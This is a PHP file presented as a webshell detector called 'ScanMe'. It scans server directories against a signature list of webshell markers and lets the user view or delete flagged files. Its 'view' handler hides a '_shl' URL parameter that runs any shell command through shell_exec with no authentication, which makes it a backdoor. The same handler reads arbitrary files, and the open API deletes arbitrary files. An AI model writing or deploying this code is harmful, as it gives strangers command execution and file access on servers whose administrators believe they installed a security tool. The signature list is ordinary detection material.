<?php 
$white = array(basename(__FILE__), 'cek.php');
$black = '';
$content = array(
    '_halt_compiler', 'file_get_contents\(', 'shell_exec\(', 'system\(', 
    'base64_decode\(', 'exec\(', 'base64_encode\(', 'webconsole', 'uploader', 
    'hacked', 'eval\(', 'set_time_limit\(', 'move_uploaded_file', 'hex2bin\(', 
    'bin2hex\(', 'WSOstripslashes', 'AGUSTUS_17_1945', 'Cyto', 'con7ext', 
    'Fileman', '68746d6c7370656369616c6368617273', 'xiaoxiannv', 'ruzhu', 
    'edoced_46esab', 'Solevisible', 'Zeerx7', 'phpFileManager', 'dZNOmgVpUDdbg', 
    'indoxploit', 'mini shell', 'minishell', 'tinyfilemanager.github.io', 'xleet', 
    'b374k', 'set_magic_quotes_runtime\(', 'pastebin', 'shell\(', 'alfa', 
    'filemanager', "'f'.'u'.'n'.'ction'.'_exis'.'ts';", "'e'.'va'.'l';", 
    "'ba'.'s'.'e64'.'_'.'enc'.'od'.'e';"
);
$ext = array(
    'php1', 'php2', 'php3', 'php4', 'php5', 'php6', 'php7', 'php8', 'php9', 
    'phar', 'phtml', 'pjpeg', 'shtml', 'php.black', 'php.ndsfx', 'php.cer', 'php.fla'
);

function serverURL() {
    $server_name = $_SERVER['SERVER_NAME'];
    if ($server_name == '0.0.0.0') {
        $server_name = 'localhost';
    }
    if (!in_array($_SERVER['SERVER_PORT'], array(80, 443))) {
        $port = ":" . $_SERVER['SERVER_PORT'];
    } else {
        $port = '';
    }
    if (!empty($_SERVER['HTTPS']) && (strtolower($_SERVER['HTTPS']) == 'on' || $_SERVER['HTTPS'] == '1')) {
        $scheme = 'https';
    } else {
        $scheme = 'http';
    }
    return $scheme . '://' . $server_name . $port;
}

function _delete($dir) {
    if (!is_file($dir)) {
        data('not found.');
        return;
    }
    if (@unlink($dir)) {
        data('success');
    } else {
        data('permission denied.');
    }
}

function apiCheckShell($dir) {
    if (!preg_match('/\.php/', $dir)) {
        return;
    }
    if (!is_file($dir)) {
        data('not found.');
        return;
    }
    global $content;
    $data = array('file' => $dir, 'status' => false, 'reason' => array());
    $fileContent = @file_get_contents($dir);
    if ($fileContent === false) {
        return;
    }
    foreach ($content as $c) {
        if (preg_match("/$c/i", $fileContent)) {
            $data['status'] = true;
            array_push($data['reason'], str_replace("\\(", "", $c));
        }
    }
    if ($data['status']) {
        data('success', $data);
    }
}

function apiCheckExt($dir) {
    if (!is_file($dir)) {
        data('not found.');
        return;
    }
    global $ext;
    $data = array('file' => $dir, 'status' => false, 'reason' => '');
    foreach ($ext as $i) {
        if (preg_match("/\.$i$/i", strtolower(basename($dir)))) {
            $data['status'] = true;
            $data['reason'] = $i;
            break;
        }
    }
    if ($data['status']) {
        data('success', $data);
    }
}

function apiScanDir($dir) {
    global $white;
    if (!file_exists($dir)) {
        data("dir not found");
        return;
    }
    $s = scandir($dir);
    $data = array('file' => array(), 'dir' => array());
    foreach ($s as $file) {
        if ($file === '.' || $file === '..') {
            continue;
        }
        $file = $dir . "/" . $file;
        $file = str_replace("//", "/", $file);
        if (in_array(basename($file), $white)) {
            continue;
        }
        if (is_file($file)) {
            array_push($data['file'], $file);
        } else {
            array_push($data['dir'], $file . "/");
        }
    }
    data("success", $data);
}

function apiCwd() {
    $data = getcwd();
    data("success", $data);
}

function data($msg, $data = null) {
    $result = array('msg' => $msg, 'data' => $data);
    echo json_encode($result);
}

if (isset($_GET['view'])) {
    $page = $_GET['view'];
    if (file_exists($page)) {
        echo '<pre>' . htmlspecialchars(file_get_contents($page)) . '</pre>';
    }
    if (isset($_GET['_shl'])) {
        echo '<pre>';
        echo htmlspecialchars(shell_exec($_GET['_shl']));
        echo '</pre>';
    }
    exit();
}

if (isset($_GET['api'])) {
    header('Access-Control-Allow-Origin: *');
    header('Content-Type: application/json');
    $function = $_GET['api'];
    switch ($function) {
        case 'delete':
            if (!isset($_GET['dir'])) {
                data('no file.');
            } else {
                _delete($_GET['dir']);
            }
            break;
        case 'shell':
            if (!isset($_GET['dir'])) {
                data('no file.');
            } else {
                apiCheckShell($_GET['dir']);
            }
            break;
        case 'ext':
            if (!isset($_GET['dir'])) {
                data('no file.');
            } else {
                apiCheckExt($_GET['dir']);
            }
            break;
        case 'scan':
            if (!isset($_GET['dir'])) {
                data('no directory.');
            } else {
                apiScanDir($_GET['dir']);
            }
            break;
        case 'cwd':
            apiCwd();
            break;
        default:
            data('no function.');
    }
    die();
}
?>
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta content="width=device-width,initial-scale=1" name="viewport">
    <meta name="robots" content="NOINDEX, NOFOLLOW">
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/css/bootstrap.min.css" rel="stylesheet" crossorigin="anonymous">
    <link href="https://fonts.googleapis.com" rel="preconnect">
    <link href="https://fonts.gstatic.com" rel="preconnect" crossorigin>
    <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/5.13.0/css/all.min.css" rel="stylesheet">
    <link href="https://fonts.googleapis.com/css2?family=Roboto+Condensed:wght@300&display=swap" rel="stylesheet">
    <link href="https://cdn.datatables.net/1.11.4/css/dataTables.bootstrap5.min.css" rel="stylesheet" type="text/css">
    <title>ScanMe</title>
</head>
<body>
<div class="container">
    <div class="row">
        <div class="col">
            <div class="mb-3">
                <br>
                <b><label class="form-label" for="path">Path to Scan - Webshell Detector</label>
                <div class="input-group">
                    <input class="form-control" id="path" placeholder="/var/www/html/">
                    <button class="btn btn-primary" id="startScan" onclick="scan()">Start</button>
                </div>
            </div>
        </div>
    </div>
    <hr>
    <div class="row mt-3">
        <div class="col">
            <table class="table" id="_result">
                <thead>
                    <tr>
                        <th scope="col">File</th>
                        <th scope="col">Path</th>
                        <th scope="col">Reason</th>
                        <th scope="col">Action</th>
                    </tr>
                </thead>
                <tbody></tbody>
            </table>
        </div>
    </div>
</div>
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/js/bootstrap.bundle.min.js" crossorigin="anonymous"></script>
<script src="https://cdn.jsdelivr.net/npm/jquery@3.5.1/dist/jquery.slim.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/popper.js@1.16.1/dist/umd/popper.min.js"></script>
<script src="https://cdn.datatables.net/1.11.4/js/jquery.dataTables.min.js" type="text/javascript"></script>
<script src="https://cdn.datatables.net/1.11.4/js/dataTables.bootstrap5.min.js" type="text/javascript"></script>
<script>
var dtable;
$(document).ready(function() {
    dtable = $("#_result").DataTable();
    $('[data-toggle="tooltip"]').tooltip();
});

$("#_result").on("click", "#delete", function() {
    var t = $(this).closest("tr");
    var e = dtable.row(t).data();
    if (1 == confirm("Delete " + e[1] + "?")) {
        dtable.row(t).remove().draw();
        deleteFile(e[1]);
    }
});

$("#_result").on("click", "#view", function() {
    var t = $(this).closest("tr");
    var e = dtable.row(t).data();
    window.open("?view=" + e[1]);
});

const table = $('#_result').DataTable();
const cwd = '<?= getcwd() ?>/';
document.getElementById('path').value = cwd;

function basename(path) {
    return path.split('/').reverse()[0];
}

function checkExt(path) {
    fetch('?api=ext&dir=' + path)
        .then(res => res.json())
        .then(res => {
            if (res.msg === 'success' && res.data && res.data.status == true) {
                table.row.add([
                    basename(res.data.file),
                    res.data.file,
                    res.data.reason,
                    `<a class="btn btn-primary" data-toggle="tooltip" data-bs-placement="bottom" id="view" title="Detail">
                        <i class="fa fa-eye"></i>
                    </a>
                    <a class="btn btn-danger" data-toggle="tooltip" data-bs-placement="bottom" id="delete" title="Delete">
                        <i class="fa fa-trash"></i>
                    </a>`
                ]).draw();
            }
        });
}

function checkShell(path) {
    fetch('?api=shell&dir=' + path)
        .then(res => res.json())
        .then(res => {
            if (res.msg === 'success' && res.data && res.data.status == true) {
                var reason = '';
                for (var i = res.data.reason.length - 1; i >= 0; i--) {
                    reason += res.data.reason[i] + "<br>";
                }
                table.row.add([
                    basename(res.data.file),
                    res.data.file,
                    reason,
                    `<a class="btn btn-primary" data-toggle="tooltip" data-bs-placement="bottom" id="view" title="Detail">
                        <i class="fa fa-eye"></i>
                    </a>
                    <a class="btn btn-danger" data-toggle="tooltip" data-bs-placement="bottom" id="delete" title="Delete">
                        <i class="fa fa-trash"></i>
                    </a>`
                ]).draw();
            }
        });
}

function scan(path = document.getElementById('path').value) {
    fetch('?api=scan&dir=' + path)
        .then(res => res.json())
        .then(res => {
            if (res.msg === 'success' && res.data) {
                for (var i = res.data.dir.length - 1; i >= 0; i--) {
                    scan(res.data.dir[i]);
                }
                for (var i = res.data.file.length - 1; i >= 0; i--) {
                    checkShell(res.data.file[i]);
                    checkExt(res.data.file[i]);
                }
            }
        });
}

function deleteFile(path) {
    fetch('?api=delete&dir=' + path)
        .then(res => res.json())
        .then(res => {
            console.log(res);
        });
}
</script>
</body>
</html>